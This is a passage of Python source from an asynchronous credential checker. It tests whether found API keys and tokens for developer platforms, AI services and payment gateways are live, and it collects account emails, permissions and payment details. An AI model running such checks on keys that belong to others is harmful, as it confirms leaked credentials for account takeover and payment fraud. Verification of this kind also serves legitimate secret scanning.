            if resp.status == 200:
                data = await resp.json()
                if data.get("ok"):
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["team"] = data.get("team", "")
                    result.account_info["user"] = data.get("user", "")
                    result.account_info["team_id"] = data.get("team_id", "")
                    result.account_info["url"] = data.get("url", "")
                else:
                    result.is_live = False
                    result.confidence = 1.0
                    result.error = data.get("error", "")
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_github(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate GitHub personal access token."""
        session = await self._get_session()
        headers = {
            "Authorization": f"token {result.key_full}",
            "Accept": "application/vnd.github.v3+json",
        }
        async with session.get(
            "https://api.github.com/user",
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                result.is_live = True
                result.confidence = 1.0
                result.account_info["login"] = data.get("login", "")
                result.account_info["name"] = data.get("name", "")
                result.account_info["email"] = data.get("email", "")
                result.account_info["repos"] = str(data.get("public_repos", 0))
                # Check scopes
                scopes = resp.headers.get("X-OAuth-Scopes", "")
                result.permissions = [s.strip() for s in scopes.split(",") if s.strip()]
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_google_api(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Google API key (via Maps geocode — free tier)."""
        session = await self._get_session()
        url = (
            f"https://maps.googleapis.com/maps/api/geocode/json"
            f"?address=1600+Amphitheatre+Parkway&key={result.key_full}"
        )
        async with session.get(
            url, timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                status = data.get("status", "")
                if status == "OK":
                    result.is_live = True
                    result.confidence = 1.0
                    result.permissions = ["geocoding"]
                elif status == "REQUEST_DENIED":
                    # Key exists but geocoding not enabled — still valid key
                    error_msg = data.get("error_message", "")
                    if "not authorized" in error_msg.lower():
                        result.is_live = True
                        result.confidence = 0.7
                        result.account_info["note"] = "Key valid but API not enabled"
                    else:
                        result.is_live = False
                        result.confidence = 0.8
                elif status == "OVER_QUERY_LIMIT":
                    result.is_live = True
                    result.confidence = 0.9
                    result.account_info["note"] = "Rate limited — key is active"
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_telegram(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Telegram Bot token."""
        session = await self._get_session()
        url = f"https://api.telegram.org/bot{result.key_full}/getMe"
        async with session.get(
            url, timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                if data.get("ok"):
                    bot = data.get("result", {})
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["bot_name"] = bot.get("first_name", "")
                    result.account_info["username"] = bot.get("username", "")
                    result.account_info["bot_id"] = str(bot.get("id", ""))
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_discord(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Discord Bot token."""
        session = await self._get_session()
        headers = {"Authorization": f"Bot {result.key_full}"}
        async with session.get(
            "https://discord.com/api/v10/users/@me",
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                result.is_live = True
                result.confidence = 1.0
                result.account_info["username"] = data.get("username", "")
                result.account_info["id"] = data.get("id", "")
                result.account_info["bot"] = str(data.get("bot", False))
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_paypal(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate PayPal Client ID via OAuth2 token endpoint."""
        # PayPal needs both client_id and secret — we can only check if client_id gets a response
        session = await self._get_session()
        # Try to get an OAuth2 token (will fail without secret, but 401 vs 400 tells us if ID is real)
        auth = aiohttp.BasicAuth(result.key_full, "dummy_secret_for_probe")
        async with session.post(
            "https://api-m.paypal.com/v1/oauth2/token",
            data={"grant_type": "client_credentials"},
            auth=auth,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                # Somehow got a token — secret was valid too
                data = await resp.json()
                result.is_live = True
                result.confidence = 1.0
                result.account_info["scope"] = data.get("scope", "")[:200]
                result.account_info["app_id"] = data.get("app_id", "")
            elif resp.status == 401:
                # 401 = client_id exists but wrong secret — still useful info
                result.is_live = True  # Client ID is valid
                result.confidence = 0.7
                result.account_info["note"] = "Client ID valid, secret needed"
            else:
                result.is_live = False
                result.confidence = 0.8

    async def _validate_razorpay(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Razorpay key via payments endpoint."""
        session = await self._get_session()
        auth = aiohttp.BasicAuth(result.key_full, "")
        async with session.get(
            "https://api.razorpay.com/v1/payments?count=1",
            auth=auth,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                result.is_live = True
                result.confidence = 1.0
                items = data.get("items", [])
                result.account_info["payments_count"] = str(data.get("count", 0))
                if items:
                    result.account_info["last_payment"] = str(items[0].get("amount", 0))
                    result.account_info["currency"] = items[0].get("currency", "")
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_openai(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate OpenAI API key via models endpoint."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        async with session.get(
            "https://api.openai.com/v1/models",
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                result.is_live = True
                result.confidence = 1.0
                models = data.get("data", [])
                result.account_info["models_count"] = str(len(models))
                gpt4 = any("gpt-4" in m.get("id", "") for m in models)
                result.account_info["has_gpt4"] = str(gpt4)
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            elif resp.status == 429:
                result.is_live = True
                result.confidence = 0.9
                result.account_info["note"] = "Rate limited but key is valid"
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_anthropic(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Anthropic API key via models endpoint."""
        session = await self._get_session()
        headers = {
            "x-api-key": result.key_full,
            "anthropic-version": "2023-06-01",
        }
        async with session.get(
            "https://api.anthropic.com/v1/models",
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                result.is_live = True
                result.confidence = 1.0
                data = await resp.json()
                models = data.get("data", [])
                result.account_info["models_count"] = str(len(models))
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            elif resp.status == 429:
                result.is_live = True
                result.confidence = 0.9
                result.account_info["note"] = "Rate limited but key is valid"
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_shopify(
        self, result: KeyValidation, extra: Dict
    ):
        """Validate Shopify access token — needs store domain context."""
        # Shopify tokens need the store domain; we can try a generic check
        # The token format is shpat_ — if we find it in context with a store URL, use that
        store = extra.get("domain", extra.get("store", ""))
        if not store:
            result.error = "No store domain in context"
            return
        if not store.endswith(".myshopify.com"):
            store = f"{store}.myshopify.com"
        session = await self._get_session()
        headers = {"X-Shopify-Access-Token": result.key_full}
        async with session.get(
            f"https://{store}/admin/api/2024-01/shop.json",
            headers=headers,
            timeout=aiohttp.ClientTimeout(total=self.timeout),
        ) as resp:
            if resp.status == 200:
                data = await resp.json()
                shop = data.get("shop", {})
                result.is_live = True
                result.confidence = 1.0
                result.account_info["shop_name"] = shop.get("name", "")
                result.account_info["plan"] = shop.get("plan_name", "")
                result.account_info["domain"] = shop.get("domain", "")
            elif resp.status == 401:
                result.is_live = False
                result.confidence = 1.0
            else:
                result.error = f"HTTP {resp.status}"

    async def _validate_braintree(
        self, result: KeyValidation, extra: Dict
    ):
        """
        Validate Braintree tokenization key (sandbox_*/production_*).

        Braintree tokenization keys are used client-side to initialize the
        Braintree SDK. We validate by hitting the Braintree GraphQL
        configuration endpoint — a valid key returns a 200 with the
        merchant config; an invalid key returns 403 or error.
        """
        session = await self._get_session()
        key = result.key_full
        # Determine environment from key prefix
        if key.startswith("production_"):
            base = "https://payments.braintree-api.com"
        else:
            base = "https://payments.sandbox.braintree-api.com"

        headers = {
            "Authorization": f"Bearer {key}",
            "Content-Type": "application/json",
            "Braintree-Version": "2024-08-01",
        }
        # GraphQL query to fetch configuration — lightweight, read-only
        payload = {
            "query": "query { clientConfiguration { environment } }",
        }
        try:
            async with session.post(
                f"{base}/graphql",
                json=payload,
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    errors = data.get("errors", [])
                    env_val = ""
                    try:
                        env_val = data["data"]["clientConfiguration"]["environment"]
                    except (KeyError, TypeError):
                        pass
                    if env_val:
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["environment"] = env_val
                        result.account_info["gateway"] = "braintree"
                    elif not errors:
                        result.is_live = True
                        result.confidence = 0.9
                        result.account_info["gateway"] = "braintree"
                    else:
                        # 200 with GraphQL errors — likely invalid/expired token
                        result.is_live = False
                        result.confidence = 0.8
                        result.error = errors[0].get("message", "GraphQL error")[:200]
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_adyen(
        self, result: KeyValidation, extra: Dict
    ):
        """
        Validate Adyen API key or client key.

        API keys: tested against /v70/paymentMethods (needs merchant account).
        Client keys (test_*/live_*): tested against the checkout session endpoint.
        """
        session = await self._get_session()
        key = result.key_full

        # Client keys (test_XXX / live_XXX) — validate via JS init endpoint
        if key.startswith(("test_", "live_")):
            env = "test" if key.startswith("test_") else "live"
            url = f"https://checkoutshopper-{env}.adyen.com/checkoutshopper/v1/analytics/log?clientKey={key}"
            try:
                async with session.post(
                    url, json={"events": []},
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    if resp.status in (200, 204, 422):
                        result.is_live = True
                        result.confidence = 0.9
                        result.account_info["environment"] = env
                        result.account_info["gateway"] = "adyen"
                    elif resp.status in (401, 403):
                        result.is_live = False
                        result.confidence = 1.0
                    else:
                        result.error = f"HTTP {resp.status}"
            except Exception as e:
                result.error = str(e)[:200]
            return

        # Full API keys — test against paymentMethods
        headers = {
            "X-API-key": key,
            "Content-Type": "application/json",
        }
        payload = {
            "merchantAccount": extra.get("merchant", "UNKNOWN"),
            "countryCode": "US",
            "amount": {"value": 100, "currency": "USD"},
        }
        try:
            async with session.post(
                "https://checkout-test.adyen.com/v70/paymentMethods",
                json=payload, headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    methods = data.get("paymentMethods", [])
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["payment_methods"] = str(len(methods))
                    result.account_info["gateway"] = "adyen"
                elif resp.status == 403:
                    # 403 with a valid key format but wrong merchant account
                    text = await resp.text()
                    if "merchant" in text.lower() or "account" in text.lower():
                        result.is_live = True
                        result.confidence = 0.7
                        result.account_info["note"] = "Key valid, merchant account unknown"
                        result.account_info["gateway"] = "adyen"
                    else:
                        result.is_live = False
                        result.confidence = 0.9
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_checkout(
        self, result: KeyValidation, extra: Dict
    ):
        """
        Validate Checkout.com pk_*/sk_* keys.

        PK keys: validate via instruments endpoint.
        SK keys: validate via payment-methods endpoint.
        """
        session = await self._get_session()
        key = result.key_full

        # Determine if sandbox or live
        if "_sbox_" in key or "_test_" in key:
            base = "https://api.sandbox.checkout.com"
        else:
            base = "https://api.checkout.com"

        if key.startswith("sk_"):
            # Secret key — try to list event types (read-only)
            headers = {"Authorization": f"Bearer {key}"}
            try:
                async with session.get(
                    f"{base}/event-types",
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    if resp.status == 200:
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["gateway"] = "checkout.com"
                        result.account_info["key_type"] = "secret"
                    elif resp.status == 401:
                        result.is_live = False
                        result.confidence = 1.0
                    else:
                        result.error = f"HTTP {resp.status}"
            except Exception as e:
                result.error = str(e)[:200]
        else:
            # Public key — try to request a payment session
            headers = {
                "Authorization": f"Bearer {key}",
                "Content-Type": "application/json",
            }
            payload = {
                "source": {"type": "token", "token": "tok_test"},
                "amount": 100,
                "currency": "USD",
            }
            try:
                async with session.post(
                    f"{base}/tokens",
                    json={"type": "card", "number": "4242424242424242",
                          "expiry_month": 12, "expiry_year": 2030, "cvv": "100"},
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    if resp.status in (200, 201):
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["gateway"] = "checkout.com"
                        result.account_info["key_type"] = "public"
                    elif resp.status in (401, 403):
                        result.is_live = False
                        result.confidence = 1.0
                    elif resp.status == 422:
                        # Key accepted but payload invalid — key is valid
                        result.is_live = True
                        result.confidence = 0.9
                        result.account_info["gateway"] = "checkout.com"
                        result.account_info["key_type"] = "public"
                    else:
                        result.error = f"HTTP {resp.status}"
            except Exception as e:
                result.error = str(e)[:200]

    async def _validate_flutterwave(
        self, result: KeyValidation, extra: Dict
    ):
        """
        Validate Flutterwave secret/public key.

        FLWSECK keys: test against /v3/transactions (needs auth).
        FLWPUBK keys: test against /v3/charges?type=bank_transfer.
        """
        session = await self._get_session()
        key = result.key_full
        headers = {"Authorization": f"Bearer {key}"}

        # Both FLWSECK and FLWPUBK can hit the transactions endpoint
        try:
            async with session.get(
                "https://api.flutterwave.com/v3/transactions?page=1&limit=1",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["gateway"] = "flutterwave"
                    result.account_info["status"] = data.get("status", "")
                    meta = data.get("meta", {}).get("page_info", {})
                    result.account_info["total_records"] = str(meta.get("total_records", "0"))
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    # ─────────────────────────────────────────────
    #   v7.0: NEW VALIDATORS (12 additional services)
    # ─────────────────────────────────────────────

    async def _validate_heroku(self, result: KeyValidation, extra: Dict):
        """Validate Heroku API key by querying /account."""
        session = await self._get_session()
        headers = {
            "Authorization": f"Bearer {result.key_full}",
            "Accept": "application/vnd.heroku+json; version=3",
        }
        try:
            async with session.get(
                "https://api.heroku.com/account",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["email"] = data.get("email", "")
                    result.account_info["name"] = data.get("name", "")
                    result.account_info["verified"] = str(data.get("verified", False))
                    result.permissions.append("account:read")
                    # Check for apps
                    try:
                        async with session.get(
                            "https://api.heroku.com/apps",
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as apps_resp:
                            if apps_resp.status == 200:
                                apps = await apps_resp.json()
                                result.account_info["app_count"] = str(len(apps))
                                result.permissions.append("apps:read")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_digitalocean(self, result: KeyValidation, extra: Dict):
        """Validate DigitalOcean API token by querying /v2/account."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.digitalocean.com/v2/account",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    account = data.get("account", {})
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["email"] = account.get("email", "")
                    result.account_info["status"] = account.get("status", "")
                    result.account_info["droplet_limit"] = str(account.get("droplet_limit", 0))
                    result.permissions.append("account:read")
                    # Check droplets
                    try:
                        async with session.get(
                            "https://api.digitalocean.com/v2/droplets?per_page=1",
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as drop_resp:
                            if drop_resp.status == 200:
                                d = await drop_resp.json()
                                result.account_info["droplet_count"] = str(d.get("meta", {}).get("total", 0))
                                result.permissions.append("droplets:read")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_datadog(self, result: KeyValidation, extra: Dict):
        """Validate Datadog API key by checking /api/v1/validate."""
        session = await self._get_session()
        headers = {"DD-API-KEY": result.key_full}
        try:
            async with session.get(
                "https://api.datadoghq.com/api/v1/validate",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = data.get("valid", False)
                    result.confidence = 1.0
                    result.account_info["service"] = "datadog"
                    result.permissions.append("api:validate")
                elif resp.status == 403:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_newrelic(self, result: KeyValidation, extra: Dict):
        """Validate New Relic license key via NerdGraph API."""
        session = await self._get_session()
        headers = {
            "Api-Key": result.key_full,
            "Content-Type": "application/json",
        }
        query = '{"query": "{ actor { user { name email } } }"}'
        try:
            async with session.post(
                "https://api.newrelic.com/graphql",
                headers=headers,
                data=query,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    user = data.get("data", {}).get("actor", {}).get("user", {})
                    if user:
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["name"] = user.get("name", "")
                        result.account_info["email"] = user.get("email", "")
                        result.permissions.append("nerdgraph:query")
                    elif data.get("errors"):
                        result.is_live = False
                        result.confidence = 0.8
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_sentry(self, result: KeyValidation, extra: Dict):
        """Validate Sentry DSN by sending a test event."""
        session = await self._get_session()
        import re as _re
        dsn_match = _re.match(
            r'https?://([a-f0-9]+)@(?:o\d+\.)?sentry\.io/(\d+)',
            result.key_full,
        )
        if not dsn_match:
            result.error = "Invalid DSN format"
            return
        public_key = dsn_match.group(1)
        project_id = dsn_match.group(2)
        store_url = f"https://sentry.io/api/{project_id}/store/"
        headers = {
            "Content-Type": "application/json",
            "X-Sentry-Auth": f"Sentry sentry_version=7, sentry_key={public_key}",
        }
        payload = '{"message": "key validation test", "level": "debug"}'
        try:
            async with session.post(
                store_url,
                headers=headers,
                data=payload,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status in (200, 202):
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["project_id"] = project_id
                    result.permissions.append("events:write")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_pagerduty(self, result: KeyValidation, extra: Dict):
        """Validate PagerDuty API key by querying /users."""
        session = await self._get_session()
        headers = {
            "Authorization": f"Token token={result.key_full}",
            "Content-Type": "application/json",
        }
        try:
            async with session.get(
                "https://api.pagerduty.com/users?limit=1",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["service"] = "pagerduty"
                    total = data.get("total", 0)
                    result.account_info["user_count"] = str(total)
                    result.permissions.append("users:read")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_cloudflare(self, result: KeyValidation, extra: Dict):
        """Validate Cloudflare API key/token by checking /user."""
        session = await self._get_session()
        key = result.key_full
        if len(key) == 40 or '_' in key or '-' in key:
            headers = {"Authorization": f"Bearer {key}"}
        else:
            headers = {
                "X-Auth-Key": key,
                "X-Auth-Email": extra.get("email", "unknown@example.com") if extra else "unknown@example.com",
            }
        try:
            async with session.get(
                "https://api.cloudflare.com/client/v4/user",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("success"):
                        result.is_live = True
                        result.confidence = 1.0
                        user = data.get("result", {})
                        result.account_info["email"] = user.get("email", "")
                        result.account_info["username"] = user.get("username", "")
                        result.permissions.append("user:read")
                        try:
                            async with session.get(
                                "https://api.cloudflare.com/client/v4/zones?per_page=1",
                                headers=headers,
                                timeout=aiohttp.ClientTimeout(total=self.timeout),
                            ) as zones_resp:
                                if zones_resp.status == 200:
                                    zd = await zones_resp.json()
                                    result.account_info["zone_count"] = str(
                                        zd.get("result_info", {}).get("total_count", 0)
                                    )
                                    result.permissions.append("zones:read")
                        except Exception as _exc:
                            logger.debug(f"Suppressed Exception: {_exc}")
                            pass
                    else:
                        result.is_live = False
                        result.confidence = 0.9
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_notion(self, result: KeyValidation, extra: Dict):
        """Validate Notion integration token by querying /v1/users/me."""
        session = await self._get_session()
        headers = {
            "Authorization": f"Bearer {result.key_full}",
            "Notion-Version": "2022-06-28",
        }
        try:
            async with session.get(
                "https://api.notion.com/v1/users/me",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["type"] = data.get("type", "")
                    result.account_info["name"] = data.get("name", "")
                    result.account_info["bot_owner"] = str(
                        data.get("bot", {}).get("owner", {}).get("type", "")
                    )
                    result.permissions.append("users:read")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_linear(self, result: KeyValidation, extra: Dict):
        """Validate Linear API key via GraphQL viewer query."""
        session = await self._get_session()
        headers = {
            "Authorization": result.key_full,
            "Content-Type": "application/json",
        }
        payload = '{"query": "{ viewer { id name email } }"}'
        try:
            async with session.post(
                "https://api.linear.app/graphql",
                headers=headers,
                data=payload,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    viewer = data.get("data", {}).get("viewer", {})
                    if viewer:
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["name"] = viewer.get("name", "")
                        result.account_info["email"] = viewer.get("email", "")
                        result.permissions.append("viewer:read")
                    elif data.get("errors"):
                        result.is_live = False
                        result.confidence = 0.9
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_vercel(self, result: KeyValidation, extra: Dict):
        """Validate Vercel token by querying /v2/user."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.vercel.com/v2/user",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    user = data.get("user", {})
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["username"] = user.get("username", "")
                    result.account_info["email"] = user.get("email", "")
                    result.permissions.append("user:read")
                    try:
                        async with session.get(
                            "https://api.vercel.com/v9/projects?limit=1",
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as proj_resp:
                            if proj_resp.status == 200:
                                result.permissions.append("projects:read")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_supabase(self, result: KeyValidation, extra: Dict):
        """Validate Supabase service key by querying auth endpoint."""
        import base64
        import json as _json
        session = await self._get_session()
        key = result.key_full

        project_url = None
        try:
            parts = key.split(".")
            if len(parts) == 3:
                payload_b64 = parts[1] + "=" * (4 - len(parts[1]) % 4)
                payload = _json.loads(base64.urlsafe_b64decode(payload_b64))
                iss = payload.get("iss", "")
                if "supabase" in iss:
                    project_url = iss.replace("/auth/v1", "")
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        if not project_url:
            result.error = "Could not determine Supabase project URL from JWT"
            return

        headers = {
            "apikey": key,
            "Authorization": f"Bearer {key}",
        }
        try:
            async with session.get(
                f"{project_url}/rest/v1/",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["project_url"] = project_url
                    result.permissions.append("rest:read")
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 0.9
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    # ─────────────────────────────────────────────
    #   v7.1: ADDITIONAL GATEWAY & SERVICE VALIDATORS
    # ─────────────────────────────────────────────

    async def _validate_paystack(self, result: KeyValidation, extra: Dict):
        """Validate Paystack secret key via /transaction endpoint."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.paystack.co/transaction?perPage=1",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    if data.get("status"):
                        result.is_live = True
                        result.confidence = 1.0
                        result.account_info["gateway"] = "paystack"
                        meta = data.get("meta", {})
                        result.account_info["total"] = str(meta.get("total", 0))
                        result.permissions.append("transactions:read")
                    else:
                        result.is_live = False
                        result.confidence = 0.8
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_mollie(self, result: KeyValidation, extra: Dict):
        """Validate Mollie API key via /v2/organizations/me."""
        session = await self._get_session()
        headers = {"Authorization": f"Bearer {result.key_full}"}
        try:
            async with session.get(
                "https://api.mollie.com/v2/organizations/me",
                headers=headers,
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["gateway"] = "mollie"
                    result.account_info["name"] = data.get("name", "")
                    result.account_info["email"] = data.get("email", "")
                    result.permissions.append("organizations:read")
                elif resp.status == 401:
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_recurly(self, result: KeyValidation, extra: Dict):
        """Validate Recurly API key via /v2/accounts (Basic Auth)."""
        session = await self._get_session()
        auth = aiohttp.BasicAuth(result.key_full, "")
        headers = {"Accept": "application/xml"}
        try:
            async with session.get(
                "https://v3.recurly.com/sites",
                headers={
                    "Authorization": f"Basic {base64.b64encode(result.key_full.encode()).decode()}",
                    "Accept": "application/vnd.recurly.v2021-02-25+json",
                },
                timeout=aiohttp.ClientTimeout(total=self.timeout),
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    result.is_live = True
                    result.confidence = 1.0
                    result.account_info["gateway"] = "recurly"
                    sites = data.get("data", [])
                    if sites:
                        result.account_info["site"] = sites[0].get("subdomain", "")
                    result.permissions.append("sites:read")
                elif resp.status in (401, 403):
                    result.is_live = False
                    result.confidence = 1.0
                else:
                    result.error = f"HTTP {resp.status}"
        except Exception as e:
            result.error = str(e)[:200]

    async def _validate_authnet(self, result: KeyValidation, extra: Dict):
        """Validate Authorize.net Login ID + Transaction Key pair.

        Sends a getTransactionListRequest to the sandbox endpoint.
        Both login ID and transaction key are needed — if only one is
        available, the validator records partial info.
        """
        login_id = result.key_full
        trans_key = extra.get("secret", extra.get("transaction_key", ""))

        if not trans_key:
            # We may have the transaction key as the primary value
            # if the login_id annotation was extracted separately
            result.error = "Need both Login ID and Transaction Key"
            result.confidence = 0.3
            return

        session = await self._get_session()
        # Try production first, then sandbox
        for endpoint in [
            "https://api.authorize.net/xml/v1/request.api",
            "https://apitest.authorize.net/xml/v1/request.api",
        ]:
            payload = {
                "authenticateTestRequest": {
                    "merchantAuthentication": {
                        "name": login_id,
                        "transactionKey": trans_key,
                    }
                }
            }
            try:
                async with session.post(
                    endpoint, json=payload,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    if resp.status == 200:
                        data = await resp.json()
                        msg_code = data.get("messages", {}).get("resultCode", "")
                        if msg_code == "Ok":
                            result.is_live = True
                            result.confidence = 1.0
                            result.account_info["gateway"] = "authorize.net"
                            result.account_info["endpoint"] = endpoint
                            result.permissions.append("authenticate:test")
                            return
            except Exception:
                continue

        result.is_live = False
        result.confidence = 0.8

    async def _validate_nmi(self, result: KeyValidation, extra: Dict):
        """Validate NMI (Network Merchants) security key via transaction query."""
        session = await self._get_session()
